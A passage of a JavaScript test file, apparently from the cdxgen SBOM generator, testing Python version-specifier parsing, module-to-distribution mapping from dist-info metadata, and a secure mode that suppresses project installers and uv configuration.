        prop(p, "cdx:pypi:versionSpecifiers"),
        prop(p, "cdx:pypi:manifestSourceType"),
      ]);
      assert.deepStrictEqual(summary, [
        ["plaindep", "9.9.9", ">=2.0,<3", undefined],
        ["pinned", "1.2.3", undefined, undefined],
        ["werkzeug", "3.0.3", "!=3.0.0,==3.0.3", undefined],
        ["wild", "9.9.9", "==1.*", undefined],
        ["arb", "1.0", "===1.0", undefined],
        ["mkr", "1.0", undefined, undefined],
        ["tri", "1.0", "===1.0,!=0.9", undefined],
        ["arb8", "1.0", "===1.0", undefined],
        ["y", "1.0", "===1.0", undefined],
        ["p3", "1.0.post1", ">=0.1,===1.0.post1", undefined],
        ["sp1", "1.0", "===1.0", undefined],
        ["sp4", "1.0", "===1.0", undefined],
        ["sp8", "1.0", "!=0.5,===1.0", undefined],
        ["o1", "9.9.9", "===1.*", undefined],
        ["o4", "9.9.9", "===1.0.*", undefined],
        ["sp9", "1.0", "===1.0,!=0.5", undefined],
        ["paren", "1.0", undefined, undefined],
        ["paren2", "1.5", ">=1.0,==1.5", undefined],
        ["paren3", "1.0", undefined, undefined],
        ["marked", "9.9.9", ">=1.0", undefined],
        ["commented", "9.9.9", ">=1.0", undefined],
        ["late", "9.9.9", ">= 1.0", undefined],
        ["extras", "9.9.9", undefined, undefined],
        ["acme-sdk", undefined, undefined, "url"],
        ["acme-core", undefined, undefined, "url"],
        ["nospace", undefined, undefined, "url"],
        ["signed", undefined, undefined, "url"],
        ["gitdep", undefined, undefined, "url"],
        ["mk", undefined, undefined, "url"],
        ["both-ways", undefined, undefined, "url"],
      ]);
    } finally {
      for (const [name, value] of Object.entries({
        PYPI_URL: previousPypiUrl,
        CDXGEN_RS_DISABLE: previousRsDisable,
      })) {
        if (value === undefined) {
          delete process.env[name];
        } else {
          process.env[name] = value;
        }
      }
    }
  });
});

describe("getPyModules with names that are not ASCII", () => {
  it("keeps a module an installed distribution provides and skips the rest", async () => {
    const projectDir = createMockEnv("parsedeps-unicode-project", {});
    const site = createMockEnv("parsedeps-unicode-site", {
      "lib/python3.12/site-packages/nandu-1.0.dist-info/METADATA":
        "Name: nandu\nVersion: 1.0\n",
      "lib/python3.12/site-packages/nandu-1.0.dist-info/top_level.txt":
        "ñandú\n",
    });
    const slicesFile = join(projectDir, "deps.slices.json");
    writeFileSync(
      slicesFile,
      JSON.stringify({
        modules: [
          { name: "ñandú", version: "", versionSpecifiers: "" },
          { name: "café", version: "", versionSpecifiers: ">=1" },
        ],
      }),
    );
    const previousPypiUrl = process.env.PYPI_URL;
    const previousRsDisable = process.env.CDXGEN_RS_DISABLE;
    process.env.PYPI_URL = "http://127.0.0.1:1/pypi/";
    process.env.CDXGEN_RS_DISABLE = "fetch";
    const agentGet = sinon.stub().callsFake(async (url) => ({
      statusCode: 200,
      body: {
        info: { name: url.split("/")[4], version: "1.0", classifiers: [] },
        releases: {},
        urls: [],
      },
    }));
    const warnings = [];
    const originalWarn = console.warn;
    console.warn = (message) => warnings.push(String(message));
    try {
      const { resetBatchFetchAvailability } = await import(
        "../inventory/fetchBatch.js"
      );
      resetBatchFetchAvailability();
      const { getPyModules: mockedGetPyModules } = await esmock(
        "./pythonutils.js",
        {},
        {
          "../core/httpClient.js": {
            createHttpClient: sinon.stub().returns({ get: agentGet }),
          },
        },
      );
      const retMap = await mockedGetPyModules(
        projectDir,
        [],
        { depsSlicesFile: slicesFile },
        [site],
      );
      assert.deepStrictEqual(
        retMap.pkgList.map((p) => p.name),
        ["nandu"],
      );
      // Other code on the scan path may warn too, for example about a
      // host it stops contacting, so only the warnings about these modules
      // are counted.
      const skipWarnings = warnings.filter(
        (message) => message.includes("café") || message.includes("ñandú"),
      );
      assert.deepStrictEqual(skipWarnings.length, 1, JSON.stringify(warnings));
      assert.ok(!skipWarnings[0].includes("ñandú"), skipWarnings[0]);
      assert.ok(!skipWarnings[0].includes("requirement"), skipWarnings[0]);
    } finally {
      console.warn = originalWarn;
      for (const [name, value] of Object.entries({
        PYPI_URL: previousPypiUrl,
        CDXGEN_RS_DISABLE: previousRsDisable,
      })) {
        if (value === undefined) {
          delete process.env[name];
        } else {
          process.env[name] = value;
        }
      }
    }
  });
});

describe("mapInstalledPyModules", () => {
  it("names the distribution behind an imported module from RECORD and top_level.txt", () => {
    const venv = mkdtempSync(join(tmpdir(), "cdxgen-venv-map-"));
    try {
      const site = join(venv, "lib", "python3.12", "site-packages");
      const write = (rel, text) => {
        mkdirSync(join(site, rel, ".."), { recursive: true });
        writeFileSync(join(site, rel), text);
      };
      // liboqs-python ships no top_level.txt; its RECORD lists oqs/.
      write(
        "liboqs_python-0.16.0.2.dist-info/METADATA",
        "Metadata-Version: 2.4\nName: liboqs-python\nVersion: 0.16.0.2\n",
      );
      write(
        "liboqs_python-0.16.0.2.dist-info/RECORD",
        "oqs/__init__.py,sha256=x,10\noqs/oqs.py,sha256=y,20\nliboqs_python-0.16.0.2.dist-info/RECORD,,\n../../../bin/tool,sha256=z,1\n",
      );
      write(
        "PyYAML-6.0.2.dist-info/METADATA",
        "Name: PyYAML\nVersion: 6.0.2\n",
      );
      write("PyYAML-6.0.2.dist-info/top_level.txt", "_yaml\nyaml\n");
      write(
        "six-1.16.0.dist-info/RECORD",
        "six.py,sha256=a,1\n__pycache__/six.cpython-312.pyc,,\n",
      );
      // Two distributions providing one module say nothing about which one
      // the program uses.
      write("a-1.0.dist-info/top_level.txt", "shared\n");
      write("b-1.0.dist-info/top_level.txt", "shared\n");
      write(
        "typing_extensions-4.12.2.dist-info/METADATA",
        "Name: typing_extensions\nVersion: 4.12.2\n",
      );
      // A dist-info file installed as a symbolic link is still read.
      write("store/top_level.txt", "typing_extensions\n");
      symlinkSync(
        join(site, "store", "top_level.txt"),
        join(site, "typing_extensions-4.12.2.dist-info", "top_level.txt"),
      );
      const mapping = mapInstalledPyModules([venv]);
      assert.strictEqual(mapping.get("typing_extensions"), "typing_extensions");
      assert.strictEqual(mapping.get("oqs"), "liboqs-python");
      assert.strictEqual(mapping.get("yaml"), "PyYAML");
      assert.strictEqual(mapping.get("six"), "six");
      assert.strictEqual(mapping.has("_yaml"), false);
      assert.strictEqual(mapping.has("shared"), false);
      assert.strictEqual(mapping.has("__pycache__"), false);
      assert.strictEqual(mapInstalledPyModules([join(venv, "none")]).size, 0);
    } finally {
      rmSync(venv, { recursive: true, force: true });
    }
  });
});

// Tests that touch the console or the process environment would disturb the
// tests that run next to them, so these helpers use neither: the virtual
// environment is the temporary directory the function is given.
const runInstallerCase = async ({ secure, files, target, venvFiles }) => {
  const projectDir = createMockEnv(
    `installer_case_${Math.random().toString(36).slice(2)}`,
    files,
  );
  const venvDir = join(projectDir, ".venv");
  mkdirSync(venvDir, { recursive: true });
  for (const [name, content] of Object.entries(venvFiles || {})) {
    writeFileSync(join(venvDir, name), content);
  }
  const commands = [];
  const envs = [];
  const mocks = {
    "../core/fs.js": {
      safeSpawnSync: (command, args, spawnOptions) => {
        commands.push([command, ...args]);
        envs.push(spawnOptions?.env);
        return { status: 0, stdout: "", stderr: "" };
      },
    },
  };
  if (secure) {
    mocks["../core/activity.js"] = { isSecureMode: true };
  }
  const { getPipFrozenTree: getPipFrozenTreeMocked } = await esmock(
    "./pythonutils.js",
    mocks,
  );
  await getPipFrozenTreeMocked(
    projectDir,
    join(projectDir, target),
    venvDir,
    undefined,
    undefined,
    () => [],
  );
  return { commands, envs };
};

describe("getPipFrozenTree() project installers in secure mode", () => {
  const installers = ["poetry", "pdm", "pixi", "uv", "rye"];
  for (const target of [
    "poetry.lock",
    "pdm.lock",
    "pixi.lock",
    "uv.lock",
    "requirements.lock",
  ]) {
    it(`does not run an installer for ${target}`, async () => {
      const { commands } = await runInstallerCase({
        secure: true,
        files: { [target]: "" },
        target,
      });
      for (const command of commands) {
        assert.ok(
          !installers.includes(command[0]),
          `unexpected command ${command.join(" ")}`,
        );
        assert.ok(
          !command.includes("poetry") && !command.includes("uv"),
          `unexpected command ${command.join(" ")}`,
        );
      }
    });
  }

  it("still runs poetry install outside secure mode", async () => {
    const { commands } = await runInstallerCase({
      secure: false,
      files: { "poetry.lock": "" },
      target: "poetry.lock",
    });
    assert.ok(
      commands.some((command) => command.includes("poetry")),
      JSON.stringify(commands),
    );
  });

  it("keeps the project directory off the Python path in secure mode", async () => {
    const pythonSteps = (result) =>
      result.commands
        .map((command, index) => [command, result.envs[index]])
        .filter(([command]) => command.includes("-m"));
    const secure = await runInstallerCase({
      secure: true,
      files: { "requirements.txt": "requests==2.32.0\n" },
      target: "requirements.txt",
    });
    assert.ok(pythonSteps(secure).length > 0, JSON.stringify(secure.commands));
    for (const [command, env] of pythonSteps(secure)) {
      assert.strictEqual(env?.PYTHONSAFEPATH, "1", command.join(" "));
    }
    const open = await runInstallerCase({
      secure: false,
      files: { "requirements.txt": "requests==2.32.0\n" },
      target: "requirements.txt",
    });
    for (const [, env] of pythonSteps(open)) {
      assert.strictEqual(env?.PYTHONSAFEPATH, process.env.PYTHONSAFEPATH);
    }
  });

  it("does not run rye to bootstrap pip in secure mode", async () => {
    const { commands } = await runInstallerCase({
      secure: true,
      files: {
        "requirements.txt": "requests==2.32.0\n",
        "requirements.lock": "",
        ".rye": "",
      },
      target: "requirements.txt",
      venvFiles: { "pyvenv.cfg": "version_info = 3.12.1\nhome = /usr/bin" },
    });
    assert.ok(!commands.some((command) => command[0] === "rye"));
  });
});

describe("uv invocations in secure mode", () => {
  const uvVenvFiles = {
    "pyvenv.cfg": "version_info = 3.12.1\nuv = 0.11.0\nhome = /usr/bin",
  };

  it("ignores the configuration of the project and installs wheels only", async () => {
    const { commands } = await runInstallerCase({
      secure: true,
      files: { "requirements.txt": "requests==2.32.0\n" },
      target: "requirements.txt",
      venvFiles: uvVenvFiles,
    });
    const uvCommands = commands.filter((command) => command[0] === "uv");
    assert.ok(uvCommands.length >= 1, JSON.stringify(commands));
    for (const command of uvCommands) {
      assert.strictEqual(command[1], "--no-config", command.join(" "));
      assert.ok(command.includes("--no-build"), command.join(" "));
    }
  });

  it("keeps the arguments unchanged outside secure mode", async () => {
    const { commands } = await runInstallerCase({
      secure: false,
      files: { "requirements.txt": "requests==2.32.0\n" },
      target: "requirements.txt",
      venvFiles: uvVenvFiles,
    });
    const uvCommands = commands.filter((command) => command[0] === "uv");
    assert.ok(uvCommands.length >= 1, JSON.stringify(commands));
    for (const command of uvCommands) {
      assert.deepStrictEqual(command.slice(1, 3), ["pip", "install"]);
      assert.ok(!command.includes("--no-config"));
    }
  });

  it("does not run uv sync or pixi install from the lock file helpers", async () => {
    const commands = [];
    {
      const { createUVLock: createUVLockMocked } = await esmock(
        "./pythonutils.js",
        {
          "../core/activity.js": { isSecureMode: true },
          "../core/fs.js": {
            safeSpawnSync: (command, args) => {
              commands.push([command, ...args]);
              return { status: 0, stdout: "", stderr: "" };
            },
          },
        },
      );
      createUVLockMocked(baseTempDir, {});
      const { generatePixiLockFile } = await esmock("./parsers-python.js", {
        "../core/projectTooling.js": { isSecureModeActive: () => true },
        "../core/fs.js": {
          safeSpawnSync: (command, args) => {
            commands.push([command, ...args]);
            return { status: 0, stdout: "", stderr: "" };
          },
        },
      });
      assert.strictEqual(generatePixiLockFile(baseTempDir), false);
    }
    assert.deepStrictEqual(commands, []);
  });
});

describe("messages of a failed uv run", () => {
  it("reports one coded warning per directory and folds repeats", async () => {
    const actualFs = await import("../core/fs.js");
    const { createUVLock } = await esmock("./pythonutils.js", {
      "../core/fs.js": {
        ...actualFs,
        safeSpawnSync: () => ({ status: 1, stdout: "", stderr: "boom" }),
      },
    });
    const directories = [join("tmp", "uv-one"), join("tmp", "uv-two")];
    for (const directory of directories) {
      createUVLock(directory, {});
    }
    const group = getNoteGroups().find((entry) => entry.kind === "CDX1405");
    assert.strictEqual(group.ecosystem, "py");
    assert.strictEqual(group.severity, "warning");
    for (const directory of directories) {
      assert.ok(group.subjects.includes(directory), directory);
    }
  });
});
